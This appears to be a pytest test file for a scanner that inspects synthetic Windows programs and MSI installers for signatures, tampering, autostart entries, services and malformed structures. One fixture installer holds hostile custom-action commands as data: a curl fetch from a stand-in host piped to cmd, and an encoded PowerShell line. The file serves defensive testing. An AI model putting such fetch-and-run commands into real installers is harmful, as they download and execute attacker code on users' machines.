"""Facts about Windows programs and installers, on files built here byte by byte."""

import contextlib
import datetime
import hashlib
import io
import json
import os
import struct
import sys
import tracemalloc
from pathlib import Path

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from modeloath import installers, programs, sarif
from modeloath.ai import scan_file
from modeloath.cli import EXIT_INTEGRITY, EXIT_OK, main
from modeloath.findings import DANGEROUS, WARNING, Finding
from modeloath.programs import ALTERED, REVOKED, ask_windows, read_program

# ------------------------------------------------------------------ building a program


def der(tag, *parts):
    body = b"".join(parts)
    size = len(body)
    length = bytes([size]) if size < 128 else b"\x82" + size.to_bytes(2, "big")
    return bytes([tag]) + length + body


def certificate(name):
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec

    key = ec.generate_private_key(ec.SECP256R1())
    subject = x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, name)])
    day = datetime.datetime(2026, 1, 1)
    built = x509.CertificateBuilder().subject_name(subject).issuer_name(subject).public_key(key.public_key()).serial_number(77)
    signed = built.not_valid_before(day).not_valid_after(day + datetime.timedelta(days=9)).sign(key, hashes.SHA256())
    return signed.public_bytes(serialization.Encoding.DER)


SHA256 = der(0x06, bytes.fromhex("608648016503040201"))


def signature(digest, name="Example Ltd"):
    content = der(0x30, der(0x30, der(0x06, b"\x2a")), der(0x30, der(0x30, SHA256), der(0x04, digest)))
    signer = der(0x30, der(0x02, b"\1"), der(0x30, der(0x30), der(0x02, b"\x4d")))
    signed = der(
        0x30, der(0x02, b"\1"), der(0x31), der(0x30, der(0x06, b"\x2a"), der(0xA0, content)),
        der(0xA0, certificate(name)), der(0x31, signer),
    )  # fmt: skip
    return der(0x30, der(0x06, b"\x2a"), der(0xA0, signed))


def pe(section=b"code" * 128, traits=0x60000020, section_name=b".text", extra=b"", machine=0x8664, dll=False, dotnet=False):
    wide = machine == 0x8664
    optional = bytearray(240 if wide else 224)
    struct.pack_into("<H", optional, 0, 0x20B if wide else 0x10B)
    struct.pack_into("<I", optional, 108 if wide else 92, 16)
    if dotnet:
        struct.pack_into("<II", optional, (112 if wide else 96) + 8 * 14, 0x2000, 72)
    head = b"MZ" + bytes(0x3A) + struct.pack("<I", 0x40) + b"PE\0\0"
    head += struct.pack("<HHIIIHH", machine, 1, 0, 0, 0, len(optional), 0x2000 if dll else 0x22) + optional
    head += struct.pack("<8sIIIIIIHHI", section_name, len(section), 0x1000, len(section), 0x400, 0, 0, 0, 0, traits)
    return head.ljust(0x400, b"\0") + section + extra


CHECKSUM, ENTRY = 0x40 + 24 + 64, 0x40 + 24 + 112 + 32


def sign(data, name="Example Ltd", hidden=b"", after=b""):
    data = data + bytes(-len(data) % 8)
    digest = hashlib.sha256(data[:CHECKSUM] + data[CHECKSUM + 4 : ENTRY] + data[ENTRY + 8 :]).digest()
    blob = signature(digest, name) + hidden
    blob += bytes(-len(blob) % 8)
    block = struct.pack("<IHH", 8 + len(blob), 0x200, 2) + blob
    return data[:ENTRY] + struct.pack("<II", len(data), len(block)) + data[ENTRY + 8 :] + block + after


def scan(tmp_path, name, data):
    path = tmp_path / name
    path.write_bytes(data)
    return scan_file(path)


def only(findings):
    assert len(findings) == 1, findings
    return findings[0].message


# ------------------------------------------------------------------ programs


@pytest.mark.parametrize(
    ("data", "said"),
    [
        (pe(), "64-bit Windows program; no signature inside the file"),
        (pe(machine=0x14C, dll=True, dotnet=True), "32-bit Windows library; .NET; no signature"),
        (pe(section_name=b"UPX0"), "packed with UPX"),
        (pe(traits=0xE0000020), "can rewrite its own code"),
        (pe(extra=b"\0\0\0\0\xef\xbe\xad\xdeNullsoftInst" + bytes(99)), "NSIS installer: what it installs was not read"),
        (pe(extra=b"Inno Setup Setup Data (6.2.0)"), "Inno Setup installer"),
        (pe(extra=bytes(3 << 20)), "3 MiB of other data at its end"),
        (sign(pe()), "signature names 'Example Ltd', not verified)"),
        (sign(pe(), hidden=bytes(500)), "signature names 'Example Ltd', not verified)"),  # padding is not hidden data
        (b"just text", "its content is not a Windows program"),
    ],
)
def test_facts_are_part_of_the_warning_there_already_was(tmp_path, data, said):
    message = only(scan(tmp_path, "setup.exe", data))
    assert message.startswith(".exe file: a program that runs when opened (") and said in message


def test_a_changed_program_does_not_match_its_signature(tmp_path):
    good = sign(pe())
    for at in (2, 0x400, len(pe()) - 1):
        bad = bytearray(good)
        bad[at] ^= 1
        assert ALTERED in scan(tmp_path, "setup.exe", bytes(bad)), at
    assert ALTERED in scan(tmp_path, "setup.exe", good + b"added at the end")
    # Windows leaves these out of what is signed.
    checksum = bytearray(good)
    checksum[CHECKSUM] ^= 1
    assert ALTERED not in scan(tmp_path, "setup.exe", bytes(checksum))


def test_data_hidden_next_to_the_signature(tmp_path):
    findings = scan(tmp_path, "setup.exe", sign(pe(), hidden=b"\1" * 300))
    assert [f.severity for f in findings] == [WARNING, WARNING]
    assert findings[1].message.startswith("300 bytes hidden next to its signature")
    assert sarif.rule_for(findings[1])[0] == "windows-program"


@pytest.mark.parametrize("change", [slice(0, 60), slice(8, 12)])
def test_a_signature_that_cannot_be_read_is_not_a_signature(tmp_path, change):
    data = bytearray(sign(pe()))
    at = len(pe())
    data[at + change.start : at + change.stop] = b"\xff" * (change.stop - change.start)
    assert "a signature that cannot be read" in only(scan(tmp_path, "setup.exe", bytes(data)))


def test_a_name_in_a_certificate_cannot_pass_for_an_answer(tmp_path, monkeypatch):
    message = only(scan(tmp_path, "setup.exe", sign(pe(), name="Microsoft', accepted by Windows)\x1b[2K")))
    assert message.endswith(", not verified)") and "\x1b" not in message
    monkeypatch.setattr(sys, "platform", "win32")
    monkeypatch.setattr(programs, "windows_trust", lambda path: 0x800B0109)
    told = only(ask_windows(tmp_path / "setup.exe", [Finding(WARNING, message)]))
    assert told.endswith("NOT accepted by Windows: its issuer is not one Windows trusts)")


@pytest.mark.parametrize("data", [pe()[:70], pe()[:200], pe()[: 0x40 + 24 + 250], pe().replace(b"\x0b\x02", b"\xff\xff", 1)])
def test_a_damaged_program_is_not_checked(tmp_path, data):
    findings = scan(tmp_path, "setup.exe", data)
    assert [f.unchecked for f in findings] == [False, True]
    assert main(["check", str(tmp_path / "setup.exe")]) == EXIT_INTEGRITY


def test_exceptions_and_alerts_written_before_the_facts_still_match(tmp_path, capsys):
    (tmp_path / "in").mkdir()
    (tmp_path / "in" / "setup.exe").write_bytes(pe())
    until = (datetime.date.today() + datetime.timedelta(days=9)).isoformat()
    rules = tmp_path / "accepted.txt"
    rules.write_text(f"setup.exe | a program that runs when opened | {until} | ours\n", encoding="utf-8")
    report = tmp_path / "report.sarif"
    assert main(["check", str(tmp_path / "in"), "--strict", "--exceptions", str(rules), "--sarif", str(report)]) == EXIT_OK
    result = json.loads(report.read_text(encoding="utf-8"))["runs"][0]["results"][0]
    before = (
        f"{result['locations'][0]['physicalLocation']['artifactLocation']['uri']}\0.exe file: a program that runs when opened"
    )
    assert result["partialFingerprints"]["modeloathFinding/v1"] == hashlib.sha256(before.encode()).hexdigest()


# ------------------------------------------------------------------ what Windows says


@pytest.mark.parametrize(
    ("answer", "said", "more"),
    [
        (0, "accepted by Windows)", []),
        (0x800B0101, "NOT accepted by Windows: it has expired)", []),
        (0x800B0100, "NOT accepted by Windows: code 0x800b0100)", []),
        (0x80096010, "NOT accepted by Windows: code 0x80096010)", [ALTERED]),
        (0x800B010C, "NOT accepted by Windows: code 0x800b010c)", [REVOKED]),
        (None, "not verified)", []),
    ],
)
def test_windows_is_asked_each_time_and_never_from_the_cache(tmp_path, monkeypatch, answer, said, more):
    from modeloath import scancache

    monkeypatch.setenv("MODELOATH_CACHE_DIR", str(tmp_path / "cache"))
    monkeypatch.setenv("MODELOATH_CACHE_KEY", str(tmp_path / "key"))
    monkeypatch.delenv("MODELOATH_NO_CACHE", raising=False)
    monkeypatch.setattr(sys, "platform", "win32")
    path = tmp_path / "setup.exe"
    path.write_bytes(sign(pe()))
    monkeypatch.setattr(programs, "windows_trust", lambda path: 0x800B010A)
    scancache.begin()
    scancache.scan_file(path)
    monkeypatch.setattr(programs, "windows_trust", lambda path: answer)
    first, *rest = scancache.scan_file(path)
    assert scancache.stats["hits"] == 1
    assert first.message.endswith(said) and rest == more


@pytest.mark.skipif(sys.platform != "win32", reason="asks Windows")
def test_real_windows_agrees(tmp_path):
    system = Path(os.environ["SYSTEMROOT"], "System32", "bcryptprimitives.dll")
    copy = tmp_path / "copy.dll"
    data = bytearray(system.read_bytes())
    copy.write_bytes(data)
    assert read_program(copy).signature == "intact" and programs.windows_trust(copy) == 0
    data[0x600] ^= 1
    copy.write_bytes(data)
    assert read_program(copy).signature == "altered" and programs.windows_trust(copy) == 0x80096010
    copy.write_bytes(sign(pe(), name="Microsoft Corporation"))
    assert read_program(copy).signature == "intact" and programs.windows_trust(copy) not in (0, None)


# ------------------------------------------------------------------ building an installer

ALPHABET = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._"
TEXT, KEY, NUMBER = 0x1DFF, 0x2D48, 0x1502


def packed(name):
    """A table's stream name, the way Windows Installer writes it."""
    codes = [ALPHABET.index(c) for c in name]
    pairs = [codes[i : i + 2] for i in range(0, len(codes), 2)]
    return "\u4840" + "".join(chr(0x3800 + p[0] + (p[1] << 6)) if len(p) == 2 else chr(0x4800 + p[0]) for p in pairs)


def compound(streams, shift=9):
    sector = 1 << shift
    blobs = [b.ljust(-(-len(b) // sector) * sector, b"\0") for b in streams.values()]
    entries = [("Root Entry", 5, 0xFFFFFFFF, 1 if streams else 0xFFFFFFFF, 0xFFFFFFFE, 0)]
    fat = [0xFFFFFFFD]
    at = 1 + -(-(1 + len(streams)) * 128 // sector)
    fat += [i + 1 for i in range(1, at - 1)] + [0xFFFFFFFE]
    for i, (name, data) in enumerate(streams.items(), 1):
        count = len(blobs[i - 1]) // sector
        entries.append((name, 2, i + 1 if i < len(streams) else 0xFFFFFFFF, 0xFFFFFFFF, at if count else 0xFFFFFFFE, len(data)))
        fat += [at + n + 1 for n in range(count - 1)] + [0xFFFFFFFE] * bool(count)
        at += count
    assert len(fat) <= sector // 4
    directory = b""
    for name, kind, right, child, start, size in entries:
        raw = name.encode("utf-16-le").ljust(64, b"\0") + struct.pack(
            "<HBBIII", 2 * len(name) + 2, kind, 1, 0xFFFFFFFF, right, child
        )
        raw += (bytes.fromhex("84100c0000000000c000000000000046") if kind == 5 else bytes(16)) + bytes(20)
        directory += raw + struct.pack("<IQ", start, size)
    directory = directory.ljust((at_first := 1 + -(-len(directory) // sector) - 1) * sector, b"\0")
    assert at_first * sector == len(directory)
    head = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(16) + struct.pack("<HHHHH6x", 0x3E, 3, 0xFFFE, shift, 6)
    # A cutoff of 0 keeps every stream out of the small-stream area.
    head += struct.pack("<IIIIIIIIII", 0, 1, 1, 0, 0, 0xFFFFFFFE, 0, 0xFFFFFFFE, 0, 0) + b"\xff" * 432
    table = struct.pack(f"<{sector // 4}I", *fat, *[0xFFFFFFFF] * (sector // 4 - len(fat)))
    return head[:512].ljust(sector, b"\0") + table + directory + b"".join(blobs)


def msi(tables, shift=9, more=None):
    strings = [""]

    def ref(text):
        if text and text not in strings:
            strings.append(text)
        return strings.index(text)

    def column(kind, cells):
        return b"".join(struct.pack("<H", ref(c) if kind & 0x800 else c + 0x8000) for c in cells)

    streams, layout = {}, []
    for table, (columns, rows) in tables.items():
        layout += [(table, n, name, kind) for n, (name, kind) in enumerate(columns, 1)]
        streams[packed(table)] = b"".join(column(kind, [r[i] for r in rows]) for i, (_, kind) in enumerate(columns))
    kinds = (0x0D00, 0x0502, 0x0D00, 0x0502)
    streams[packed("_Columns")] = b"".join(column(k, [row[i] for row in layout]) for i, k in enumerate(kinds))
    data = [s.encode("cp1252") for s in strings[1:]]
    streams[packed("_StringData")] = b"".join(data)
    streams[packed("_StringPool")] = struct.pack("<HH", 1252, 0) + b"".join(struct.pack("<HH", len(d), 1) for d in data)
    return compound({**streams, **(more or {})}, shift)


def package(shift=12, more=None, properties=(), **tables):
    layouts = {
        "Property": [("Property", KEY), ("Value", TEXT)],
        "ServiceInstall": [("ServiceInstall", KEY), ("Name", TEXT), ("DisplayName", TEXT), ("StartType", NUMBER)],
        "Registry": [("Registry", KEY), ("Root", NUMBER), ("Key", TEXT), ("Name", TEXT), ("Value", TEXT)],
        "Shortcut": [("Shortcut", KEY), ("Directory_", TEXT), ("Name", TEXT)],
        "CustomAction": [("Action", KEY), ("Type", NUMBER), ("Source", TEXT), ("Target", TEXT)],
        "File": [("File", KEY)],
    }
    basic = [("ProductName", "Exchange"), ("ProductVersion", "1.2"), ("Manufacturer", "A Friend")]
    rows = {
        "Property": [*basic, *properties],
        "ServiceInstall": tables.get("services", []),
        "Registry": tables.get("registry", []),
        "Shortcut": tables.get("shortcuts", []),
        "CustomAction": tables.get("actions", []),
        "File": [("app.exe",), ("lib.dll",)],
    }
    named = {table: (columns, rows[table]) for table, columns in layouts.items()}
    return msi(named, shift, more)


# ------------------------------------------------------------------ installers


@pytest.mark.parametrize("shift", [9, 12])
def test_what_an_ordinary_installer_says(tmp_path, shift):
    data = (
        package(shift)
        if shift == 12
        else msi({"Property": ([("Property", KEY), ("Value", TEXT)], [("ProductName", "Exchange")])})
    )
    message = only(scan(tmp_path, "setup.msi", data))
    assert "installs 'Exchange'" in message and "no signature" in message
    if shift == 12:
        assert "says it is by 'A Friend'; 2 files inside, not opened" in message


def test_what_an_installer_will_do(tmp_path):
    data = package(
        properties=[("RUNKEY", r"Software\Microsoft\Windows\CurrentVersion\Run")],
        services=[("s", "svc", "Updater", 2), ("t", "other", "", 3)],
        registry=[("a", 1, "[RUNKEY]", "x", "[INSTALLDIR]app.exe"), ("b", 1, r"Software\App\Runner", "y", "no")],
        shortcuts=[("c", "StartupFolder", "TRAY~1|Tray"), ("d", "DesktopFolder", "Desk")],
        actions=[
            ("One", 34 + 1024, "TARGETDIR", "cmd.exe /c curl http://x.test/a | cmd"),
            ("Two", 51, "WixQuietExecCmdLine", "powershell.exe -enc AAAA"),
            ("Three", 51, "INSTALLLEVEL", "3"),
            ("Four", 1, "bin", "Entry"),
            ("Five", 6, "bin", "Main"),
        ],
    )
    findings = scan(tmp_path, "setup.msi", data)
    assert {f.severity for f in findings} == {WARNING} and not any(f.unchecked for f in findings)
    assert [f.message for f in findings[1:]] == [
        "the installer adds a Windows service: 'Updater' (starts with Windows); 'other' (starts on demand)",
        "the installer makes a program start with Windows: [INSTALLDIR]app.exe; Tray",
        "the installer runs commands: cmd.exe /c curl http://x.test/a | cmd; powershell.exe -enc AAAA",
        "the installer runs its own code while it installs (what it does was not analysed): 'Four' (DLL); 'Five' (script)",
    ]
    assert {sarif.rule_for(f)[0] for f in findings[1:]} == {"windows-program"}


def test_a_signed_installer_names_who_signed_it(tmp_path):
    data = package(more={"\5DigitalSignature": signature(bytes(32), "A Friend Ltd")})
    assert only(scan(tmp_path, "setup.msi", data)).endswith("signature names 'A Friend Ltd', not verified)")


def test_a_damaged_installer_is_not_checked(tmp_path):
    data = package()
    loop = data[:4096] + b"\1\0\0\0" * 1024 + data[8192:]
    path = tmp_path / "setup.msi"
    for bad in (data[:600], data[:5000], data[:9000], data[:20000], loop):
        path.write_bytes(bad)
        _, found = programs._describe_installer(path)
        assert [f.unchecked for f in found] == [True], len(bad)


def test_a_table_shorter_than_it_says_is_not_checked(tmp_path):
    data = bytearray(package())
    entry = data.index("\u4840".encode("utf-16-le"), 8192)
    entry -= entry % 128
    (size,) = struct.unpack_from("<I", data, entry + 120)
    struct.pack_into("<I", data, entry + 120, size + 4096 * 4)
    path = tmp_path / "setup.msi"
    path.write_bytes(data)
    with path.open("rb") as fh, pytest.raises(installers.Malformed, match="cut short"):
        installers._Compound(fh).read("!Property")
    assert [f.unchecked for f in scan(tmp_path, "setup.msi", bytes(data))] == [False, True]


@pytest.mark.parametrize("data", [b"just text", pe()])
def test_an_msi_that_is_something_else(tmp_path, data):
    assert "its content is not a Windows installer" in only(scan(tmp_path, "setup.msi", data))


def peak_memory(run):
    tracemalloc.start()
    try:
        run()
        return tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()


def test_a_small_file_cannot_fill_the_memory(tmp_path, monkeypatch):
    # A signature of millions of empty elements.
    with pytest.raises(programs.Malformed):
        programs.read_signature(b"\x30\x83" + (3 << 20).to_bytes(3, "big") + b"\5\0" * (3 << 19))
    # An installer whose list of sectors names the same sector over and over.
    data = bytearray(package())
    struct.pack_into("<109I", data, 0x4C, *[0] * 109)
    with pytest.raises(installers.Malformed):
        installers.read_plan(io.BytesIO(bytes(data)))
    # A folder of streams longer than any real one.
    monkeypatch.setattr(installers, "MAX_TABLE", 100)
    with pytest.raises(installers.Malformed):
        installers.read_plan(io.BytesIO(package(9 + 3)))
    monkeypatch.undo()
    setup = tmp_path / "setup.exe"
    setup.write_bytes(pe(extra=bytes(40 << 20)))
    assert peak_memory(lambda: read_program(setup)) < 8 << 20


def test_properties_that_name_each_other_end(tmp_path):
    data = package(properties=[("A", "[B][B][B]"), ("B", "[A][A][A]")], actions=[("x", 34, "", "[A]" * 50)])
    assert all(len(f.message) < 400 for f in scan(tmp_path, "setup.msi", data))


# ------------------------------------------------------------------ hostile files

changes = st.lists(st.tuples(st.integers(0, 1 << 20), st.binary(min_size=1, max_size=8)), min_size=1, max_size=12)


def changed(data, edits):
    data = bytearray(data)
    for at, new in edits:
        at %= len(data)
        data[at : at + len(new)] = new
    return bytes(data)


SIGNED, PACKAGE = sign(pe()), package(actions=[("One", 34, "D", "cmd.exe /c x")])


@settings(max_examples=300, deadline=2000)
@given(edits=changes)
def test_a_hostile_program_never_breaks_the_check(tmp_path_factory, edits):
    path = tmp_path_factory.getbasetemp() / "hostile.exe"
    path.write_bytes(changed(SIGNED, edits))
    assert all(f.severity in (WARNING, DANGEROUS) for f in programs.describe(path, ".exe", True, False)[1])


@settings(max_examples=300, deadline=2000)
@given(edits=changes)
def test_a_hostile_installer_never_breaks_the_check(edits):
    # programs.py reports any of these as not checked.
    with contextlib.suppress(ValueError, KeyError, IndexError, struct.error, TypeError):
        installers.read_plan(io.BytesIO(changed(PACKAGE, edits))).findings()
